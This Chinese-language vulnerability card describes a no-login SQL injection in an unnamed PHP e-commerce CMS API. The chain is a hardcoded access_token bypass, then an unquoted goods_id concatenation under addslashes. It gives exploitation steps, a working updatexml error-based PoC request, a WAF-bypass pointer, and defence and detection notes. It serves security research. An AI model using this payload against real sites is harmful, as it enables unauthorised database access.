---
id: web-generic-sqli-api-hardcoded-access-token-unquoted-goods-id
title: 某电商 CMS 前台 API 分发：硬编码 access_token 校验放行 + addslashes 下无引号 goods_id 拼接 SQL 注入（updatexml 报错外带）
type: scenario
domain: web
path: web/generic/sqli
technique: api-hardcoded-access-token-unquoted-goods-id-sqli
tags:
- sqli
- php
- mysql
- cms
- api
- hardcoded-token
- addslashes-bypass
- error-based
- updatexml
- unquoted-concat
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1431
  verified_at: '2026-12-20T16:08:57+08:00'
  notes: 已对照原文核对（图03/04/12）：API 类 private access_token 硬编码、check_auth 比较全局注册值、goods()→get_goods(intval 只改形参副本)→get_fav 无引号拼接 goods_id、updatexml 报错回显 XPATH syntax error 与原文一致；原文 PoC 的 token 打码，卡内以 <hardcoded_access_token> 占位；未实测。
url: /docs/web/generic/sqli/web-generic-sqli-api-hardcoded-access-token-unquoted-goods-id/
draft: false
kb_aliases:
- apidata.html act=goods SQL注入
- API 接口硬编码 access_token 绕过
- addslashes 无引号拼接注入
- get_fav goods_id 注入
- 前台无需登录 API SQL 注入
- updatexml XPATH syntax error 报错注入
- 接口 token 校验绕过
---

## 一句话结论

前台 API 分发入口 `apidata.html?act=<method>`（`inc/module/apidata.php`）无需登录就 `new xxx_API()` 并反射调用 `$api->$act()`；API 类构造函数里的 `check_auth()` 把请求注册出的全局 `$access_token` 与类内 `private $access_token` 的硬编码值比对，传同值即放行。选 `act=goods`：`goods()` 在 `$uid != 0` 分支调用 `get_fav($uid, $goods_id)`，该函数把 `$goods_id` 无引号直拼进 `$where` 再进 SQL——全站 `addslashes` 对数字上下文无效，`get_goods()` 里的 `intval($goods_id)` 只作用于形参副本、不影响原值；用一个真实存在的商品 id 作前缀（如 `122`，可 1~1000 爆破）+ `uid=1`，即可以 `goods_id=122 and updatexml(1,concat(0x7e,user(),0x7e),1)--` 报错外带出 `XPATH syntax error: '~root@localhost~'`。

## 原理

- **API 分发不校验身份**：`inc/module/apidata.php` 里 `require("./inc/lib/xxx_API.php"); $ym_is_api=true; if($act){ ... }`，进入后 `$api = new xxx_API(); if(method_exists($api,$act)){ $api->$act(); }`——`act` 直接决定调哪个 API 类方法，无登录判断、无方法白名单。
- **硬编码 access_token 自校验**：API 类声明 `private $access_token = '<硬编码值>'`；`__construct($appid='', $secret='')` 里 `if(!$this->check_auth()){ die("...未授权"); }`；`check_auth()` 取 `global $access_token`（就是 `global.php` 用 `$$key = addslashes_yec($value)` 从 GET/POST 注册出来的同名变量），判断 `$this->access_token=='' || $this->access_token != $access_token` 则 `return false`，否则 `return true`。源码/安装包里读到的硬编码常量直接作为 `access_token` 参数提交即可通过（`addslashes` 对纯常量无影响）。
- **注入点在 API 可达的辅助函数**：`inc/lib/users.php` 的 `get_fav($uid, $goods_id=0, $spec='', $start=0, $pagenum=10)`：
  ```php
  if($goods_id != 0){
      $where .= ' and f.goods_id='.$goods_id;   // $goods_id 无引号拼接
  }
  if($spec != ''){
      $where .= " and f.spec='".$spec."'";      // $spec 有引号，addslashes 生效
  }
  $row = $db->queryall("... where f.uid=".$uid.$where." limit ".$start.",".$pagenum);
  ```
  `addslashes` 只转义引号，对「落在引号外/数字位置」的 `$goods_id` 完全无效；`$spec` 有引号包裹，不能走。
- **intval 只作用于副本**：`goods()` 里 `$uid=intval($uid)`（所以 `uid` 不能注入），但 `$goods_id` 未强转；先调 `get_goods($goods_id)`：函数内 `if(intval($goods_id)==0){ return false; }`，且 SQL 里 `where g.goods_id=".intval($goods_id)`——PHP 按值传参，`intval` 只改形参，`goods()` 里原来的 `$goods_id` 还是 `122 and updatexml(...)`，随后原样传给 `get_fav($uid, $goods_id)`。
- **可达性条件**：`goods()` 要求 `goods_id` 非空、`get_goods()` 查到商品（`intval` 后必须是一个存在的商品 id，原文爆破 100~1000）、商品未删除，且 `$uid` 非 0 才进 `else { $fav_user = get_fav($uid, $goods_id); }`——所以 payload 带 `uid=1`，前缀用存在的商品 id，`intval` 把 `122 and ...` 读成 122 仍能查出商品。
- **报错外带**：`updatexml(1,concat(0x7e,user(),0x7e),1)` 让 MySQL 报 `XPATH syntax error: '~root@localhost~'`，页面直接把 `SQL语句错误号：...` 回显出来；`--` 后由 SQL 模板的 ` limit ` 提供空格，注释掉尾部。
- **找点正则**：用 `["|']\.\$[0-9a-zA-Z_]+[.|;]`（引号→点→变量→点/分号）在源码里搜 SQL 拼接（原文 Notepad++ 命中 198 处），再人工筛「变量在引号外（无引号包裹）且被 API 方法调用到」的候选；`get_fav` 的 `$goods_id` 同时满足两者。
- **WAF 边界**：GET 直接带 `select ... from` 会被底层 WAF 拦成 `网址有误~`（`$getfilter` 匹配 `select from` 类模式），需要另配白名单/变量覆盖绕过（见关联卡）；`user()`、`updatexml` 这类不含 `select from` 的 payload 可直接打。

## 触发条件

- 前台存在按 `act`（或同类参数）反射调用 API 类方法的入口，API 类构造时的鉴权依赖类内硬编码的 `access_token`/密钥，且该值可从源码、安装包或泄露中获得；
- 某个 API 方法（本例 `goods`）会调用下层函数，把请求参数无引号地拼进 SQL（数字上下文），全站仅做 `addslashes`；
- 传参到 sink 之间出现的 `intval` 只作用于形参副本（PHP 按值传参）或不作用于该参数；
- 入口有存在性校验/分支条件时可用合法值作 payload 前缀（存在的商品 id 可枚举/爆破），并满足分支条件（`uid != 0`）；
- 后端若有拦截 `select from` 的 WAF，需要额外的请求通道绕过（见关联）。

## 利用步骤

1. 定位 API 入口：`inc/module/apidata.php` 确认 `act` → `$api->$act()` 的反射分发；读 `inc/lib/xxx_API.php` 找到硬编码的 `access_token` 与 `check_auth()` 的比较逻辑（全局 `$access_token` 来自请求变量注册）。
2. 找注入候选：用正则 `["|']\.\$[0-9a-zA-Z_]+[.|;]` 粗筛 SQL 拼接，再筛出「变量无引号包裹」且「被某个 API 方法调用链可达」的参数（本例 `get_fav` 的 `$goods_id`）。
3. 分析可达性：`goods()` → `get_goods($goods_id)`（intval 只影响副本，查询用 intval 后的值）→ `uid != 0` 走 `get_fav($uid, $goods_id)`；需要前缀是存在的商品 id。
4. 爆破 100~1000 找一个存在的商品 id（本例 `122`）。
5. 构造请求：`GET /apidata.html?act=goods&goods_id=122 and updatexml(1,concat(0x7e,user(),0x7e),1)--&uid=1&access_token=<硬编码值>`，从回显的 `XPATH syntax error` 读取数据。
6. 要读库表（含 `select ... from`）而 GET 被 WAF 拦时，换用白名单 + 变量覆盖通道（POST `/admin.html`，body 里 `p=apidata&...`）。

## PoC

```http
GET /apidata.html?act=goods&goods_id=122+and+updatexml(1,concat(0x7e,user(),0x7e),1)--&uid=1&access_token=<hardcoded_access_token> HTTP/1.1
Host: target

HTTP/1.1 200 OK
Content-Type: text/html; charset=UTF-8
...
SQL语句错误号：XPATH syntax error: '~root@localhost~'
```

说明：`<hardcoded_access_token>` 为 API 类内硬编码值（原文示例写 `thisisaccess_token`，实际 token 打码）；`122` 是爆破到的存在商品 id；`--` 后由 SQL 模板的 ` limit ` 提供空格。仅用于授权测试。

## 变体与关联

- 关联 [[web-php-waf-whitelist-get-p-admin-post-unfiltered-variable-overwrite]]：同一漏洞链的 WAF 绕过部分——GET 直接被 `网址有误~` 拦截时，用伪静态 `admin.html` 命中白名单跳过 POST 过滤，再用 POST `p=apidata` 覆盖路由变量。
- 关联 [[web-generic-sqli-seacms-v99-admin-unquoted-concat-leftselect-eid]]：同为 `addslashes` 下无引号拼接导致的 SQL 注入（另一套 CMS 的后台参数）。
- 关联 [[web-php-framework-phpok53-front-sqlext-token-where-injection]]：前台 token 参数 + where 拼接注入的相近形态（具体机制不同）。
- 关联 [[web-generic-auth-hardcoded-token-handlebase-admin-bypass]]：同样以硬编码 token 绕过鉴权，但那条是直接获得 admin 身份的 .NET Handler。
- 变体：API 类里还有 login/oauth_login/oauth_bind/user_bind/reg 等方法，`act` 可遍历找其它未授权/越权/信息泄露；同文件 `$where` 里其它无引号变量同理；`updatexml` 可换 `extractvalue` 或布尔/时间盲注（被 WAF 拦时）。
- 边界：类内 `access_token` 为空串会 `return false`（校验不放行）；`goods_id` 若不是以存在 id 开头会被 `get_goods` 判空退出；`uid` 被 `intval` 不能注入；上游若对参数做强制数字校验/预处理则失效。

## 检测与防御

- 防御：禁止在代码里硬编码凭证/token，API 鉴权改为服务端签发（时效 + 签名/HMAC + 绑定调用方）；API 方法分发用显式白名单而不是 `method_exists` 反射任意方法；所有 SQL 用预处理语句/参数绑定，数字参数在入口先强转 `intval` 再使用；`get_fav` 之类内部函数不要信任调用方传入的字符串。
- 检测：`apidata.html`/API 入口大量 `act=` 枚举；参数出现 `updatexml`、`extractvalue`、`sleep`、`and 1=`；`goods_id` 等数字参数出现非数字字符；`access_token` 参数值与常见硬编码值匹配。
- 分析侧：API 入口 + `addslashes` 场景下优先按「无引号数字位拼接 + intval 只改副本 + 反射分发可达」三条件筛 sink。
